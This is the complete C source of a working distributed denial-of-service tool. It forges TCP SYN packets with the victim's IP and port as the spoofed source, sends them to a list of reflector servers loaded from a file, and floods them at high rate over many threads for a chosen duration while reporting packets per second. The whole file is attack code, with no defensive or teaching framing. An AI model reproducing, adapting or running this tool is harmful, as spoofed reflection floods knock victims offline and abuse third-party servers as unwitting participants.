#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#define BATCH 256
#define POOL_VARIANTS 16
#define MAX_PKT 1460

static inline uint64_t now_ns(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ull + ts.tv_nsec;
}

static __thread uint64_t rs[4];
static inline void rng_seed(uint64_t s) {
    rs[0] = s ? s : 0x9e3779b97f4a7c15ull;
    for (int i = 1; i < 4; i++) {
        s ^= s << 13; s ^= s >> 7; s ^= s << 17;
        rs[i] = s;
    }
}
static inline uint64_t rng(void) {
    uint64_t r = rs[1] * 5;
    r = ((r << 7) | (r >> 57)) * 9;
    uint64_t t = rs[1] << 17;
    rs[2] ^= rs[0]; rs[3] ^= rs[1]; rs[1] ^= rs[2]; rs[0] ^= rs[3];
    rs[2] ^= t; rs[3] = (rs[3] << 45) | (rs[3] >> 19);
    return r;
}
static inline uint32_t rnd32(void) { return (uint32_t)(rng() >> 32); }

static uint16_t csum16(const void *buf, int len) {
    const uint8_t *p = (const uint8_t *)buf;
    uint32_t sum = 0;
    while (len > 1) { sum += (uint32_t)(p[0] << 8 | p[1]); p += 2; len -= 2; }
    if (len) sum += (uint32_t)(p[0] << 8);
    while (sum >> 16) sum = (sum & 0xffff) + (sum >> 16);
    return (uint16_t)(~sum & 0xffff);
}

typedef struct {
    uint8_t  pkt[MAX_PKT];
    uint16_t len;
    struct sockaddr_in dst;
} pool_entry;

typedef struct {
    uint32_t ip;
    uint16_t port;
} refl_t;

static pool_entry *g_pool   = NULL;
static size_t      g_pool_n = 0;
static uint16_t    g_vport;
static uint32_t    g_vip;

static atomic_int  g_run = 1;
static uint64_t    g_duration_ms = 0;
static int         g_threads = 4;
static atomic_ullong g_sent = 0;

static void ip_fill(uint8_t *p, uint32_t saddr, uint32_t daddr, uint8_t proto, uint16_t plen, uint16_t id) {
    p[0] = 0x45; p[1] = 0x00;
    p[2] = (uint8_t)(plen >> 8); p[3] = (uint8_t)plen;
    p[4] = (uint8_t)(id >> 8);   p[5] = (uint8_t)id;
    p[6] = 0x40; p[7] = 0x00;
    p[8] = 64;   p[9] = proto;
    p[10] = 0; p[11] = 0;
    memcpy(p + 12, &saddr, 4);
    memcpy(p + 16, &daddr, 4);
    uint16_t c = csum16(p, 20);
    p[10] = (uint8_t)(c >> 8); p[11] = (uint8_t)c;
}

static uint16_t tcp_sum(uint32_t sa, uint32_t da, const uint8_t *tcp, int tlen) {
    uint8_t ph[12];
    memcpy(ph, &sa, 4); memcpy(ph + 4, &da, 4);
    ph[8] = 0; ph[9] = 6;
    ph[10] = (uint8_t)(tlen >> 8); ph[11] = (uint8_t)tlen;
    uint32_t sum = 0;
    for (int i = 0; i < 12; i += 2) sum += (uint32_t)(ph[i] << 8 | ph[i + 1]);
    for (int i = 0; i < tlen; i += 2) {
        uint32_t v = (uint32_t)(tcp[i] << 8);
        if (i + 1 < tlen) v |= tcp[i + 1];
        sum += v;
    }
    while (sum >> 16) sum = (sum & 0xffff) + (sum >> 16);
    return (uint16_t)(~sum & 0xffff);
}

static void build_tcp(uint8_t *pkt, uint32_t sa, uint16_t sp, uint32_t da, uint16_t dp, uint32_t seq, uint8_t flags) {
    ip_fill(pkt, sa, da, 6, 40, (uint16_t)rnd32());
    uint8_t *t = pkt + 20;
    memset(t, 0, 20);
    t[0] = (uint8_t)(sp >> 8); t[1] = (uint8_t)sp;
    t[2] = (uint8_t)(dp >> 8); t[3] = (uint8_t)dp;
    t[4] = (uint8_t)(seq >> 24); t[5] = (uint8_t)(seq >> 16);
    t[6] = (uint8_t)(seq >> 8);  t[7] = (uint8_t)seq;
    t[12] = 0x50;
    t[13] = flags;
    t[14] = 0xff; t[15] = 0xff;
    uint16_t c = tcp_sum(sa, da, t, 20);
    t[16] = (uint8_t)(c >> 8); t[17] = (uint8_t)c;
}

static refl_t *load_reflectors(const char *path, size_t *out_n) {
    FILE *f = fopen(path, "r");
    if (!f) { perror(path); return NULL; }
    size_t cap = 4096, n = 0;
    refl_t *arr = malloc(cap * sizeof(refl_t));
    char line[256];
    while (fgets(line, sizeof(line), f)) {
        char *p = line;
        while (*p == ' ' || *p == '\t') p++;
        if (*p == '#' || *p == '\n' || *p == '\0' || *p == '\r') continue;
        char ipb[128]; unsigned port = 0;
        char *colon = strrchr(p, ':');
        if (!colon) continue;
        int iplen = (int)(colon - p);
        if (iplen <= 0 || iplen >= (int)sizeof(ipb)) continue;
        memcpy(ipb, p, iplen); ipb[iplen] = 0;
        if (sscanf(colon + 1, "%u", &port) != 1 || !port || port > 65535) continue;
        struct in_addr a;
        if (inet_aton(ipb, &a) == 0) continue;
        if (n == cap) { cap *= 2; arr = realloc(arr, cap * sizeof(refl_t)); }
        arr[n].ip = a.s_addr;
        arr[n].port = (uint16_t)port;
        n++;
    }
    fclose(f);
    *out_n = n;
    return arr;
}

static void pool_build_synack(refl_t *r, size_t n) {
    size_t vars = POOL_VARIANTS;
    size_t total = n * vars;
    size_t bytes = total * (sizeof(pool_entry) + 16);
    while (bytes > 512ull * 1024 * 1024 && vars > 1) {
        vars /= 2; total = n * vars; bytes = total * (sizeof(pool_entry) + 16);
    }
    g_pool = calloc(total, sizeof(pool_entry));
    if (!g_pool) { fprintf(stderr, "oom\n"); exit(1); }
    size_t k = 0;
    for (size_t i = 0; i < n; i++) {
        for (size_t v = 0; v < vars; v++) {
            pool_entry *e = &g_pool[k++];
            build_tcp(e->pkt, g_vip, g_vport, r[i].ip, r[i].port, rnd32(), 0x02);
            e->len = 40;
            memset(&e->dst, 0, sizeof(e->dst));
            e->dst.sin_family = AF_INET;
            e->dst.sin_addr.s_addr = r[i].ip;
            e->dst.sin_port = htons(r[i].port);
        }
    }
    g_pool_n = total;
}

static uint64_t g_start_ns;

static void *blast_worker(void *arg) {
    int id = (int)(intptr_t)arg;
    rng_seed((uint64_t)now_ns() ^ ((uint64_t)id << 32) ^ (uint64_t)pthread_self());

    int sock = socket(AF_INET, SOCK_RAW | SOCK_NONBLOCK, IPPROTO_RAW);
    if (sock < 0) { perror("socket"); return NULL; }
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    int snd = 8 * 1024 * 1024;
    setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));

    struct mmsghdr mmsg[BATCH];
    struct iovec   iov[BATCH];
    memset(mmsg, 0, sizeof(mmsg));
    for (int i = 0; i < BATCH; i++) {
        mmsg[i].msg_hdr.msg_iov = &iov[i];
        mmsg[i].msg_hdr.msg_iovlen = 1;
    }

    size_t idx = (size_t)id * 7919;
    uint64_t sent = 0;

    while (atomic_load(&g_run)) {
        if (g_duration_ms) {
            uint64_t el = (now_ns() - g_start_ns) / 1000000ull;
            if (el >= g_duration_ms) break;
        }
        size_t base = idx % g_pool_n;
        for (int i = 0; i < BATCH; i++) {
            size_t k = base + (size_t)i;
            if (k >= g_pool_n) k -= g_pool_n;
            iov[i].iov_base = g_pool[k].pkt;
            iov[i].iov_len  = g_pool[k].len;
            mmsg[i].msg_hdr.msg_name = &g_pool[k].dst;
            mmsg[i].msg_hdr.msg_namelen = sizeof(struct sockaddr_in);
            mmsg[i].msg_len = 0;
        }
        int r = sendmmsg(sock, mmsg, BATCH, 0);
        if (r > 0) {
            sent += (uint64_t)r;
            idx += (size_t)r;
            atomic_fetch_add(&g_sent, (unsigned long long)r);
        } else if (errno == EAGAIN || errno == ENOBUFS) {
            sched_yield();
        }
    }
    close(sock);
    return NULL;
}

static void on_sig(int s) { (void)s; atomic_store(&g_run, 0); }

int main(int argc, char **argv) {
    if (argc < 6) {
        fprintf(stderr, "Usage: %s <target_ip> <target_port> <reflector_file> <threads> <duration_s>\n", argv[0]);
        return 1;
    }

    struct in_addr va;
    inet_aton(argv[1], &va);
    g_vip = va.s_addr;
    g_vport = (uint16_t)atoi(argv[2]);
    
    size_t rn = 0;
    refl_t *r = load_reflectors(argv[3], &rn);
    if (!r || rn == 0) { fprintf(stderr, "[-] no reflectors loaded\n"); return 1; }

    g_threads = atoi(argv[4]);
    int dur = atoi(argv[5]);
    if (g_threads < 1) g_threads = 1;
    if (g_threads > 512) g_threads = 512;
    if (dur > 0) g_duration_ms = (uint64_t)dur * 1000ull;

    rng_seed((uint64_t)now_ns());
    pool_build_synack(r, rn);
    free(r);
    fprintf(stderr, "[*] %zu reflectors -> %zu packets in pool\n", rn, g_pool_n);

    signal(SIGINT, on_sig);
    signal(SIGTERM, on_sig);
    signal(SIGPIPE, SIG_IGN);

    g_start_ns = now_ns();
    pthread_t *tids = calloc(g_threads, sizeof(pthread_t));
    for (int i = 0; i < g_threads; i++) {
        pthread_create(&tids[i], NULL, blast_worker, (void *)(intptr_t)i);
    }

    uint64_t prev = 0;
    while (atomic_load(&g_run)) {
        sleep(1);
        uint64_t cur = atomic_load(&g_sent);
        fprintf(stderr, "[+] %llu pps | total %llu\n", (unsigned long long)(cur - prev), (unsigned long long)cur);
        prev = cur;
        if (g_duration_ms && (now_ns() - g_start_ns) / 1000000ull >= g_duration_ms) break;
    }
    atomic_store(&g_run, 0);
    for (int i = 0; i < g_threads; i++) pthread_join(tids[i], NULL);
    fprintf(stderr, "[+] finished. total=%llu\n", (unsigned long long)atomic_load(&g_sent));
    
    free(g_pool);
    return 0;
}
